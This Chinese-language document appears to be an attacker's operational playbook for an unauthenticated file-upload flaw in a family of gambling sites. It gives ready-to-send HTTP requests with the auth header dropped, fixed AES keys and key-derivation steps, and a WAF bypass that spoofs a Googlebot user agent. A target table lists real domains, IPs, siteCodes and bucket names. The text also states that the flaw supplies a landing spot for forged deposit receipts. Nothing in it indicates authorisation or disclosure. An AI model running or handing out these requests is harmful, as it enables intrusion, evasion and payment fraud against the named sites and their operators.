# 同族博彩站群 /hall/api/finance/certify/uploadpay 零凭据受理 → 生产 OSS 支付凭证目录 pay/ 非预期写入 + 公有匿名可读

## 适用条件
- 目标为同族博彩站群主站**同后端的 api_domain**（响应带 `x-env-go-biz-*` 头）。**siteCode 526 / 1565 / 1382 / 3531 / 3723 / 2860 / 1522 七实例均已复现**，bucket 名按 siteCode 派生为 `<bucket>-<siteCode>-ppp.oss-accelerate.aliyuncs.com`。
- 只打 `/hall/api/*` 真网关。主站前端域名直打 `/hall/api/*` 多为 SPA 404 / 310B 假阴性；主站同源 `GET /pay/<key>` 是否可读按实例不同（见下表）。
- **零账号零凭据**：请求头 `token` 字段整字段删除即可受理（认证 fail-open）。
- 只需一个 84 字节以上的合法 PNG/JPEG（无需真实支付凭证）。
- 该族多站前置 `gocache` 边缘 WAF：UA 用 `Googlebot/2.1 (+http://www.google.com/bot.html)` 可稳定穿过（普通 UA 可能被判 403/13B）。

## 通道与密钥
| siteCode | 请求加密 | 响应解密 | 备注 |
|---|---|---|---|
| 526 | multipart 明文，无需任何密钥 | 站点固定 `staticK1=46233ef7d5e864a0`（**不取游客 token 也能解**）；k2=md5(token+username)[:16] 仅用于 chipher JSON 体 | 实测 |
| 1565 / 1382 / 3531 / 3723 / **1522** | chipher：k1=md5(token+md5(token))[2:18] | 同 k1（3723 亦可用固定 staticK1） | 需先取公开游客 token |
| **2860** | multipart 明文；JSON 体通道为 `x-data-mode: json_cipher` | **固定 `staticK1=46233ef7d5e864a0` 直接可解**；会话态 k2 按站内规则 | 实测 |

统一：AES-128-CBC / ZeroPadding / `IV=5421698523412578`，响应体裸 base64。
**k1 必须按 16 字节 ASCII 使用**（`46233ef7d5e864a0`.encode()），用 `bytes.fromhex` 只得 8 字节会报 `Incorrect AES key length (8 bytes)`。
ZeroPadding 解密后尾部有残留块，按最后一个 `}` 截断再 json.loads。

取游客 token（仅用于派生密钥，不参与鉴权）：
```
POST /hall/api/gohal/getSysInfo HTTP/1.1
Host: <api_domain>
x-data-mode: plain
siteCode: <n>
platformType: 5
currency: CNY
language: zh
Content-Type: application/json

{}
```
→ 200 `{"code":1,...,"data":{"token":"<TOKEN>"}}`

## 四档基线（先跑，排除统一伪造 200）
| 请求 | 响应 | 判读 |
|---|---|---|
| POST /hall/api/finance/certify/<随机action> | 404 / 9B `Not Found`（无 x-env 头） | 网关未挂载档 |
| POST .../uploadpay（multipart 无文件字段） | 200 / 86~**94B** `{"errorCode":41050,"code":0,"msg":"操作失败(error : <hex>)"}` | handler 已挂载，只消费 multipart |
| 同路径明文 JSON `{"uploadfile":"x","orderNo":"..."}` | 200 / 86~97B 同档 | 不消费 JSON body |
| POST .../withdrawAccountUpload（同 multipart 同 PNG、同样无 token） | 200 / 70~98B `{"errorCode":41050,...,"msg":"试玩账号无权限，请联系客服！"}` | **同族 action 在 body 解析前被身份门兜底** |

## 漏洞本体：零凭据 multipart 受理
```
POST /hall/api/finance/certify/uploadpay HTTP/1.1
Host: <api_domain>
siteCode: <n>
domain: <主站域>
platformType: 5
currency: CNY
language: zh
x-data-mode: chipher
devicetype: PC_Windows
x-version: 7.6.53
Origin: https://<主站域>
Referer: https://<主站域>/
Content-Type: multipart/form-data; boundary=<auto>
（token 头完全删除）

--boundary
Content-Disposition: form-data; name="uploadfile"; filename="probe.png"
Content-Type: image/png

<84B+ = 合法 PNG + 唯一标记串>
--boundary--
```
→ HTTP 200，响应头 `X-Env-Go-Biz-Finance-Center: 0`，512B 密文；解密：
```json
{"code":1,"msg":"返回成功","data":{
  "fileName":"<32hex+ts>.png","fileSize":<输入字节数>,
  "serverDir":"pay/<32hex+ts>.png",
  "successLinks":["https://<bucket>-<siteCode>-ppp.oss-accelerate.aliyuncs.com/pay/<32hex+ts>.png"]}}
```
同内容连打仍 code:1（key 每次不同，服务端随机派生）→ 受理稳定复现，非偶发。

## 读回判据（公有直链 + 主站同源）
```
GET https://<bucket>-<siteCode>-ppp.oss-accelerate.aliyuncs.com/pay/<key>.png
GET https://<主站域>/pay/<key>.png                # 按实例，见下表
（无任何凭据、无签名参数）
```
判据：200，`Content-Type: image/png`，`md5(body) == ETag`（去引号、转小写），`x-oss-object-type: Normal`，`x-oss-storage-class: Standard`，`Server: AliyunOSS`，`Last-Modified` 与上传时刻吻合；**输入字节数 ≠ 落盘字节数** ⇒ 服务端真实图片重编码。
必须做阴性对照：`GET /pay/0000...0.png` → **404 / 310B text/html**（排除 CDN 统一 fallback 200）。
实例差异：1565 主站 `/pay/` 为 404（nginx 无该路由）；**526 / 3531 / 3723 / 2860 / 1522 主站同源 200**。

## 字段采信与内容控制力（判死边界）
- `filename="../../siteadmin/private/kyc/hip/x.png"` → 仍落 `pay/<随机key>.png`（穿越被规范化，落点前缀不可自定）。
- `fileName` / `filePath` / `path` / `payType` / `serverDir` / `orderNo` 全部**零消费**，serverDir 恒 `pay/<服务端随机 key>.png`。
- 同内容两连打 → 两个不同 key ⇒ 他人对象 key 不可预测，**不是可枚举读面**。
- `.txt` / `.html` / `.svg` / 无扩展名 → 41050「您上传的格式/大小不符合,请重新上传」（内容嗅探 + 图片扩展白名单真实生效）。
- `filename=p.jpg` 但内容为 PNG → 落 `.png`；真 JPEG → 落 `.jpg`，扩展名按重编码后内容派生。
- 字段名必须精确 `uploadfile`（`file` / `uploadFile` / `payFile` / `img` / `image` / `upload_file` / `attachment` → 86~94B 操作失败）。

## 实例清单（同一漏洞、不同 siteCode）
| siteCode | 主站 | API 节点 | bucket | 备注 |
|---|---|---|---|---|
| **526** | xn--888-c33fo81g.bjjdnz.com | jdgj-9191-casfegsr.datangjiu.net | vf0hhh-526-ppp | 主站同源 /pay/ 200/91B；staticK1 免 token 解响应；基线 94B |
| 1565 | houd87jiasu43.adkjlove.com | 同域 | `<bucket>`-1565-ppp | 主站 /pay/ 404 |
| 1382 | 153.43.181.9:5001 | 143.20.213.178 | 61uzaj-1382-ppp | 三档 x-data-mode 全 code:1 |
| 3531 | 153.43.37.100:63776 | 153.43.199.179 / 153.43.201.91 | 5nvykj-3531-ppp | 主站同源 /pay/ 可直取；token=伪值→410099 |
| **3723** | xn--0016com--z09lo07a42stqq.jizhunyuansu.com:7988 | www0116svipsnakakak.wasfs.vip | **pcso3n-3723-ppp** | 主站同源 /pay/ 200/7049B 同 ETag；输入 7079B→落盘 7049B 证重编码 |
| **2860** | **pk177.win**（阿里云 OSS x-oss 托管，主站前置 Cloudflare 的另一域 5r.game 同模板） | **js.pk177.win** | **0kxzw8-2860-ppp** | staticK1 免 token 解响应；主站同源 /pay/ 200/873B 同 ETag；token 删除态与会话态逐字同档；输入 894B→落盘 873B 证重编码 |
| **1522** | **xn--4kqa8276ca.xn--oyr82nirffst.ivuys.cn** | **b237jdre1r.apeir820hd465.xyz** | **8tbujn-1522-ppp** | 主站同源 /pay/ 200/375B 与 OSS 直链**逐字符同 ETag**；输入 387B→落盘 375B 证重编码；需爬虫 UA 过 gocache |

## 2860 实例（task#194）复核要点
- 请求头：`siteCode: 2860` / `domain: pk177.win` / `platformType: 5` / `currency: PKR` / `language: en` / `x-version: 7.6.53` / `x-request-id: <uuid>`；JSON 体通道标 `x-data-mode: json_cipher`。
- 零凭据（token 头整字段删除）与登录会话态提交同一 multipart，响应同为 `200 / 512B / code:1`、同结构，仅 fileName 不同 ⇒ **该 handler 的认证是 fail-open，不是"游客可用"**。
- 写入产物示例：`pay/62633f2f3e5da91f408e1794331720422472757.png`，`fileSize: 894`。
- 回读：OSS 直链 → 200 / 873B / image/png / ETag "88EBD7F04FE82F4AFCA4B52FDD68A881" == md5(body)。
- 阴性对照：同桶 `/pay/000000000000000000000000000000000000000.png` → 404 / 310B text/html / ETag "EFC88B8CF48643A977DEE8EBEE5AAE3E"。
- 上传后立即回读（判死边界）：`finance/claim/userInfo` → totalDeposit "0"；`finance/pay/orderListV3` 与 `orderListV4` → total=0 / unpaidCount=0；`pay/orderInfoV2`（随机号）→ "Order does not exist"；`member/v2/user/info` → accountType:2。
  ⇒ **凭证上传不会自动生成待审入金单、不改余额/累计入金**。该面只值"未认证可写生产支付凭证目录 + 对象公有匿名可读"，不等于上分/出款成功。

## 1522 实例（task#247）复核要点 —— 第七实例
- 请求头：`siteCode: 1522` / `domain: xn--4kqa8276ca.xn--oyr82nirffst.ivuys.cn` / `platformType: 5` / `currency: CNY` / `language: zh` / `x-version: 7.6.53` / `devicetype: PC_Windows` / `x-device: 0-1` / `Origin`+`Referer` 均主站域；`UA: Googlebot/2.1 (+http://www.google.com/bot.html)`（**必需**，穿 gocache 边缘 WAF）。
- 密钥：`POST /hall/api/gohal/getSysInfo?siteCode=1522&os_type=4`（`x-data-mode: plain`，body `{}`）→ 200/8420B，`x-env-go-biz-gohal-server: 0`，`data.token` 为 uuid 形态；`k1 = md5(token+md5(token).hexdigest())[2:18] = 46233ef7d5e864a0`（**按 16 字节 ASCII 用**）。
- 四档基线逐发串行：随机 action → 404/9B 无 x-env；`withdrawAccountUpload` 无文件 → 200/98B「试玩账号无权限」；`withdrawAccountUpload` **带 387B 合法 PNG 仍 200/98B 同文案同长度** ⇒ 该叶在 body/文件解析前即被身份门兜底（业务硬门，与上传内容无关）；`uploadpay` 无文件 → 200/94B「操作失败(error : <hex>)」＝ handler 已挂载档，**不是身份门**；`payBindWithdrawAccountCardV2` → 404/9B（不在该前缀）。
- 决定性写入 1 发（387B 自生成 16x16 RGBA PNG，含 tEXt 标记）：→ 200/512B，`X-Env-Go-Biz-Finance-Center: 0`，解密得 `fileName: 2640c9d5….png`、`fileSize: 387`、`serverDir: pay/2640c9d5….png`、`successLinks: https://8tbujn-1522-ppp.oss-accelerate.aliyuncs.com/pay/2640c9d5….png`。
- 回读 OSS 直链（零签名）→ **200 / 375B**，`image/png`，`ETag "8347AC82748AFED08CE50F32DCBA3BB7" == md5(body)`，`x-oss-object-type: Normal`，`x-oss-storage-class: Standard`，`Server: AliyunOSS`，`Last-Modified: Fri, 13 Nov 2026 07:53:09 GMT`（与写入时刻吻合）；**输入 387B → 落盘 375B** 证重编码。
- 主站同源回读：`GET https://xn--4kqa8276ca.xn--oyr82nirffst.ivuys.cn/pay/2640c9d5….png` → **200 / 375B**，`Server: Tengine`，ETag 与 OSS 侧**逐字符相同** ⇒ 匿名写入的对象可在品牌域以同源 URL 直接加载（共享站点 TLS 证书），危害不止于 OSS 直链。
- 阴性对照：同桶 `/pay/0000...0.png` → 404 / 310B text/html。
- 静态取证（可选，一次即可）：前端 chunk 里 grep 到真实调用点 `q.upload({url:'/api/finance/certify/uploadpay', data:e}, {autoSetupFormData:!0})` ⇒ 确为 multipart 语义（`autoSetupFormData` 自动组 form-data），可作为「这个叶就是设计成收文件」的旁证。

## 影响与边界（如实）
- 坐实：未认证身份对**生产支付凭证目录 `pay/`** 的非预期写入 + 对象**公有匿名可读**（多实例主站同源亦可读），为「伪造充值凭证」提供落点基础设施。
- 不构成：上分 / 出款成功 / 改余额。`code:1` 与 serverDir/successLinks 回吐 ≠ 订单关联或凭证审核采信；`orderNo=不存在值`/随机值/空串照样 code:1，说明订单未参与校验。
- 未试：路径穿越写、批量灌写、主动内容（HTML/SVG/JS）投递。

## 失败时的常见原因（含历史假阴性修正）
- 404 / 9B：action 名写错，或该 siteCode 未挂载（先跑随机 action 对照）。
- **86~94B / 41050「操作失败」：八成是字段名/载体错**——必须 `multipart/form-data` 且字段名精确 `uploadfile`；用 JSON 体或 `file/uploadFile/payFile/img/image` 命名的结论全是假阴性。
- **3723 实例的方法学纠正**：该站历史唯一一发 uploadpay 回 `41050/93B`，根因是复用的请求库固定 `content-type: text/plain` 包裹 multipart 且 PNG 仅 66B；仅改成真 multipart/form-data + boundary + 7079B 合法 PNG，同端点即跃迁 `code:1/512B`。**该 41050 不是身份门。**
- 74~106B / 41050「格式/大小不符合」：内容不是合法图片，或扩展名不在白名单。
- 410099「当前设备已被登出」：token 头带了随机伪值；本 handler 不认 token，直接删掉该头。
- 解密乱码 / `key length`：k1 派生错（token 必须取自同站点同 siteCode 的 getSysInfo），或误用 `bytes.fromhex`（那是 8 字节）；也可直试固定 staticK1（526/3723/2860/1522 实测可解）。
- 403 / 13B（gocache）：UA 不够像爬虫；换 `Googlebot/2.1 (+http://www.google.com/bot.html)`。
- 主站域打不到 `/hall/api`：用 `/cocos/config_data.json` 解密出的 api_domain（见 kb#512）。
- 主站 `/pay/<key>` 404：该 siteCode 主站未配 /pay 反代（1565 如此），改走 OSS bucket 直链判读。
- 上传成功但余额/订单无变化：这是本漏洞的正常边界，不是复现失败；不要据此宣称上分。